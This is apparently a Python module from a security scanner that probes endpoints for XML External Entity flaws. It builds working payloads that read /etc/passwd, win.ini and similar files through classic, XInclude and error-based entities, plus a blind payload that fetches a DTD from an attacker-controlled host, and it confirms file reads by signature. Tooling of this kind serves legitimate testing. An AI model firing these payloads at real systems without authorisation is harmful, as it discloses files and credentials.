"""Technique-aware XML External Entity (XXE) detection.

Sibling of :mod:`core.detection.lfi_context` / :mod:`core.detection.ssrf_context`.
The checklist corpus is ``offensive-checklist/xxe.md``; this module encodes the
real detection *process* against an ``inject(value)`` boundary where ``value``
is a full XML document. Content-Type negotiation (``application/xml`` /
``text/xml`` / converting a JSON endpoint) is the caller's responsibility --
the module only owns the payloads and the confirmations.

Techniques:

    CLASSIC      -- ``<!ENTITY xxe SYSTEM "file://...">`` + ``&xxe;``. The
                    parser inlines the file content into the element value, so
                    a distinctive file signature (passwd shape, win.ini,
                    /proc/version, SSH private key header) appearing
                    reflection-stripped and baseline-gated proves a real read.
    XINCLUDE     -- ``<xi:include parse="text" href="file://..."/>``. Works
                    when DTD processing is disabled but XInclude is not; same
                    confirmation as CLASSIC.
    ERROR_BASED  -- nested parameter-entity whose expansion carries the file
                    content into an invalid URI so the parser error quotes it
                    back (xxe.md "Error-Based XXE"). Confirmation is the same
                    file-signature match, scoped to error-shaped responses.
    BLIND_OOB    -- parameter-entity DTD fetched from an attacker-controlled
                    host (xxe.md "Blind XXE"). The caller supplies the OOB
                    host/token and polls its collector; ``oob_hit(token)``
                    answers True once the fetch is observed. If the caller
                    integrates the token via an async queue (interactsh), it
                    may pass ``oob_hit=lambda _: False`` and rely on a later
                    post-scan correlation step -- same pattern as
                    :mod:`file_upload_context`.

Every confirmation is reflection-stripped and baseline-gated (the LFI
``_FILE_SIGNATURES`` list is re-used -- the signatures are DBMS/OS content,
never substrings of the XML payloads). Pure helpers are offline testable; the
driver orchestrates them over the ``inject`` boundary, exactly like
:func:`probe_and_confirm_lfi`.
"""

from __future__ import annotations

import re
from dataclasses import dataclass
from enum import Enum
from typing import Callable, List, Optional, Tuple

try:  # reuse the canonical reflection stripper
    from vulnerability_verifier import _strip_reflection
except ImportError:  # pragma: no cover - exercised via crawler import paths
    try:
        from core.vulnerability_verifier import _strip_reflection
    except ImportError:
        def _strip_reflection(response_text: str, payload: str) -> str:
            if not response_text or not payload:
                return response_text or ""
            import html as _html
            import urllib.parse as _url
            out = response_text
            for variant in {payload, _html.escape(payload), _url.quote(payload)}:
                if variant:
                    out = re.sub(re.escape(variant), ' ', out, flags=re.IGNORECASE)
            return out


# --------------------------------------------------------------------------- #
# File-content signatures — copy of lfi_context._FILE_SIGNATURES, kept local
# so this module has no runtime dependency on lfi_context. Each pattern is
# content the OS/parser emits (passwd shape, boot.ini section, SSH key
# header, kernel banner) and is NOT a substring of any XXE payload below,
# so matching them on the stripped, baseline-diffed body is sound.
# --------------------------------------------------------------------------- #
_FILE_SIGNATURES: List[Tuple[str, str]] = [
    (r'root:[^:\n]*:0:0:[^:\n]*:/', '/etc/passwd'),
    (r'daemon:[^:\n]*:1:1:', '/etc/passwd'),
    (r'\[boot\s*loader\]', 'boot.ini'),
    (r'multi\(0\)disk\(0\)', 'boot.ini'),
    (r'\[fonts\]', 'win.ini'),
    (r'\[extensions\]', 'win.ini'),
    (r'-----BEGIN (?:RSA|DSA|EC|OPENSSH) PRIVATE KEY-----', 'private key'),
    (r'Linux version \d+\.\d+', '/proc/version'),
]


class XXETechnique(str, Enum):
    CLASSIC = "classic"
    XINCLUDE = "xinclude"
    ERROR_BASED = "error-based"
    BLIND_OOB = "blind-oob"


@dataclass(frozen=True)
class XXEFinding:
    technique: XXETechnique
    payload: str
    confidence: int
    evidence: str
    target_file: str = ""


# --------------------------------------------------------------------------- #
# Payload builders
# --------------------------------------------------------------------------- #

_UNIX_TARGETS = ("/etc/passwd", "/etc/hostname", "/proc/version")
_WIN_TARGETS = ("C:/windows/win.ini", "C:/boot.ini")


def classic_payloads() -> List[str]:
    """Classic ``<!ENTITY xxe SYSTEM file://...>`` inline-file payloads for both
    POSIX and Windows targets. One payload per target keeps the probe bounded."""
    out: List[str] = []
    for path in _UNIX_TARGETS:
        out.append(
            '<?xml version="1.0" encoding="UTF-8"?>'
            f'<!DOCTYPE t [<!ENTITY xxe SYSTEM "file://{path}">]>'
            '<t>&xxe;</t>'
        )
    for path in _WIN_TARGETS:
        out.append(
            '<?xml version="1.0" encoding="UTF-8"?>'
            f'<!DOCTYPE t [<!ENTITY xxe SYSTEM "file:///{path}">]>'
            '<t>&xxe;</t>'
        )
    return out


def xinclude_payloads() -> List[str]:
    """XInclude fallback for parsers that disable DTD but leave XInclude on."""
    out = []
    for path in _UNIX_TARGETS:
        out.append(
            '<root xmlns:xi="http://www.w3.org/2001/XInclude">'
            f'<xi:include parse="text" href="file://{path}"/></root>'
        )
    return out


def error_based_payloads() -> List[str]:
    """Nested parameter-entity: expand the file into an invalid URI so the
    parser's error message quotes the content (xxe.md "Error-Based XXE")."""
    out = []
    for path in _UNIX_TARGETS:
        # The &#x25; is a literal '%' that the parser substitutes inside the
        # DTD when it re-parses the "eval" parameter entity's replacement.
        out.append(
            '<?xml version="1.0"?>'
            '<!DOCTYPE d ['
            f'<!ENTITY % file SYSTEM "file://{path}">'
            '<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM '
            "'file:///nonexistent/%file;'>\">"
            '%eval; %error;'
            ']><d>test</d>'
        )
    return out


def oob_payload(oob_host: str, oob_token: str) -> str:
    """Parameter-entity DTD fetched from an attacker-controlled host (xxe.md
    "Blind XXE / out-of-band detection"). The token lets the caller correlate
    the callback back to this endpoint/parameter."""
    url = f"http://{oob_host}/{oob_token}.dtd"
    return (
        '<?xml version="1.0"?>'
        f'<!DOCTYPE t [<!ENTITY % xxe SYSTEM "{url}"> %xxe;]>'
        '<t>test</t>'
    )


# --------------------------------------------------------------------------- #
# Confirmation helpers
# --------------------------------------------------------------------------- #

def confirm_file_read(payload: str, response_text: str,
                      baseline_text: Optional[str] = None) -> Tuple[Optional[str], str]:
    """A distinctive file signature is present reflection-stripped AND NEW
    vs baseline. Same guard as :func:`lfi_context.confirm_file_read`.
    """
    if not response_text:
        return None, ""
    stripped = _strip_reflection(response_text, payload)
    for pattern, fname in _FILE_SIGNATURES:
        if re.search(pattern, stripped, re.I | re.M):
            if baseline_text and re.search(pattern, baseline_text, re.I | re.M):
                continue
            return fname, f"file content disclosed via XML parser ({fname}): {pattern}"
    return None, ""


# --------------------------------------------------------------------------- #
# Driver
# --------------------------------------------------------------------------- #

def probe_and_confirm_xxe(
    inject: Callable[[str], Optional[str]],
    *,
    baseline_text: Optional[str] = None,
    oob_host: Optional[str] = None,
    oob_token: Optional[str] = None,
    oob_hit: Optional[Callable[[str], bool]] = None,
) -> Optional[XXEFinding]:
    """Run the technique-typing XXE process against an ``inject`` boundary.

    ``inject(value)`` must send ``value`` as the XML body / parameter and
    return the response body (or None on transport error). The caller must
    ensure the request is parsed as XML (e.g. ``Content-Type: application/xml``).

    Tries CLASSIC, then XINCLUDE, then ERROR_BASED (all three reuse the
    file-content confirmation), then BLIND_OOB (caller's collector). Returns
    the FIRST confirmed :class:`XXEFinding`, else None.
    """
    if baseline_text is None:
        baseline_text = inject("<ping/>")

    # 1) CLASSIC ---------------------------------------------------------------
    for payload in classic_payloads():
        resp = inject(payload)
        if not resp:
            continue
        fname, evidence = confirm_file_read(payload, resp, baseline_text)
        if fname:
            return XXEFinding(XXETechnique.CLASSIC, payload, 95, evidence, fname)

    # 2) XINCLUDE --------------------------------------------------------------
    for payload in xinclude_payloads():
        resp = inject(payload)
        if not resp:
            continue
        fname, evidence = confirm_file_read(payload, resp, baseline_text)
        if fname:
            return XXEFinding(XXETechnique.XINCLUDE, payload, 90, evidence, fname)

    # 3) ERROR_BASED -----------------------------------------------------------
    for payload in error_based_payloads():
        resp = inject(payload)
        if not resp:
            continue
        fname, evidence = confirm_file_read(payload, resp, baseline_text)
        if fname:
            return XXEFinding(XXETechnique.ERROR_BASED, payload, 90,
                              f"error-channel {evidence}", fname)

    # 4) BLIND_OOB -------------------------------------------------------------
    if oob_host and oob_token and oob_hit is not None:
        payload = oob_payload(oob_host, oob_token)
        resp = inject(payload)
        # The inject() call fires the parser; the callback may arrive later.
        if oob_hit(oob_token):
            return XXEFinding(XXETechnique.BLIND_OOB, payload, 90,
                              f"OOB DTD callback received for token {oob_token}",
                              "")
    return None
